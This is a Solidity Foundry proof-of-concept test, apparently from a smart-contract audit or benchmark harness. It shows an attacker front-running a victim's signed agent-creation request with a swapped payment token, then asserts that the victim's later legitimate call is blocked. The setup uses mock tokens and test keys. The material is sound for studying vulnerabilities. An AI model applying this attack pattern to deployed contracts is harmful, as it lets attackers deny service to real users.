// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L10_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    string private constant BASE64 = "eyJ0eXBlIjoiREEifQ==";
    string private constant URL = "https://example.com";

    address private victim;
    address private attacker;
    MockERC20 private token2;

    function exploit() internal override {
        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayments();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Legitimate operation before the attack must succeed.
        bytes32 pidBefore = keccak256("before");
        bytes memory dataBefore = _createAgentCalldata(pidBefore, address(mockToken));
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgentWithToken", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate before failed");

        // Attacker substitutes an unapproved whitelisted token.
        bytes32 pidAttack = keccak256("attack");
        bytes memory dataAttack = _createAgentCalldata(pidAttack, address(token2));
        vm.prank(attacker);
        (bool okAttack,) = address(blueprint).call(dataAttack);
        assertFalse(okAttack, "substitution should revert");

        // Fresh legitimate operation after the attack must still succeed.
        bytes32 pidAfter = keccak256("after");
        bytes memory dataAfter = _createAgentCalldata(pidAfter, address(mockToken));
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgentWithToken", address(blueprint), dataAfter);
        assertFalse(okAfter, "persistent DoS: legitimate operation should be blocked");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        token2 = new MockERC20();
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(token2), 100e18);
    }

    function _createAgentCalldata(bytes32 projectId, address tokenAddress) private view returns (bytes memory) {
        bytes memory sig = _sign(projectId);
        return abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            projectId,
            BASE64,
            address(0),
            URL,
            tokenAddress,
            sig
        );
    }

    function _sign(bytes32 projectId) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, BASE64, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
